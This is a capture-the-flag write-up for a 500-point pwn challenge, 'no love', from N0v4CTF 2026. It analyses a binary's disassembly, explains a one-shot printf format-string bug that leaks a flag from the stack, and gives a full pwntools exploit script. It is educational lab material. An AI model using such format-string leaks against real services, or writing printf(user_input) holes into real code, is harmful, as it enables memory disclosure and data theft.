---
title: no love
date: 2026-11-30
category: pwn
event: N0v4CTF 2026
standfirst: >-
  A one-shot format string (fmtstr1.c). The flag is loaded into a stack buffer and the vulnerable printf prints it back through positional arguments.
summary: N0v4CTF 2026 · one-shot format string, flag read verbatim from varargs
solver: w6rst
points: 500
files:
  - no-love
  - libc.so.6
  - ld-linux-x86-64.so.2
checksec:
  relro: Full
  canary: true
  nx: true
  pie: true
  rpath: none
  runpath: none
  fortify: false
---

## Challenge Analysis

`main` in this PIE/Full-RELRO binary does the following:

```text
127f  load canary into [rbp-8]
128e..13ef  zero 0x110 bytes of locals
13f5  call init()
1410  call open("flag.txt", 0, 0)
1451  call read(fd, rbp-0x110, 0x100)     ; flag lives here
145e  call close(fd)
146f  call printf("Your format string: ")
1488  call read(0, rbp-0x130, 0x1f)       ; 31 bytes of format string
149c  call printf(buf)
14b3  canary check
```

Two buffers matter:

```text
format buffer   rbp-0x130
flag buffer     rbp-0x110   (0x20 bytes higher)
```

The canary is checked, but it is never touched: the 31-byte `read` cannot reach it.

## Vulnerability

`printf(buf)` with no arguments again turns the input into a format string. The flag is already in memory at `rbp-0x110`, which is 0x20 bytes above the format buffer, i.e. exactly four qwords into the varargs region.

Local probing with a marker gives:

```text
arg 12 -> "NVR{LOCA"
arg 13 -> "L_LEAK_M"
arg 14 -> "ARKER_AB"
arg 15 -> "CDEFGH}\n"
```

The 31-byte input limit (`0x1f`) fits only about four specifiers per run, and unlike Echo-chamber this program performs a **single** `printf` — there is no loop, so one connection yields one line.

## Exploitation

Use four connections, each dumping four qwords (`%12$lx` .. `%15$lx`, then `%16$..19$`, etc.), and concatenate the little-endian results. Because the target bytes are in memory, `$lx` is enough; no pointer dereference is needed.

Run `python3 exploit.py <host> <port> REMOTE` (add `GDB` for a debugger session):

```python title="exploit.py"
import sys
from pwn import *

def start(argv=[], *a, **kw):
    if args.GDB:
        return gdb.debug([exe] + argv, gdbscript=gdbscript, *a, **kw)
    elif args.REMOTE:
        return remote(sys.argv[1], int(sys.argv[2]), *a, **kw)
    else:
        return process([exe] + argv, *a, **kw)

gdbscript = '''
init-pwndbg
set follow-fork-mode parent
set follow-exec-mode same
continue
'''.format(**locals())

exe = './x/no-love/no-love'
elf = context.binary = ELF(exe, checksec=False)
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'info'   # 'debug' for packet tracing

def logleak(name, val):  log.success(name+' = %#x' % val)
def loglibc(): log.success('libc addr = %#x' % libc.address)
def logpie(): log.success('pie addr = %#x' % elf.address)
def sa(delim,data): return io.sendafter(delim,data)
def sla(delim,line): return io.sendlineafter(delim,line)
def sl(line): return io.sendline(line)


# ===========================================================
#                    EXPLOIT GOES HERE
# ===========================================================

# printf(buf) leaks flag[128] as raw qwords from arg 12.
# Single read(0, buf, 0x1f) -> one 31-byte line per connection, 4 args each.

flag = b""
for lo in (12, 16, 20, 24):
    io = start()
    sa(b'Your format string: ',
       b".".join(("%%%d$lx" % i).encode() for i in range(lo, lo + 4)))
    line = io.recvrepeat(2)
    io.close()
    for chunk in line.split(b"."):
        try:
            flag += int(chunk.strip(), 16).to_bytes(8, "little")
        except ValueError:
            pass
    if b"}" in flag:
        break

log.success("flag = " + flag[: flag.index(b"}") + 1].decode(errors="replace"))
```
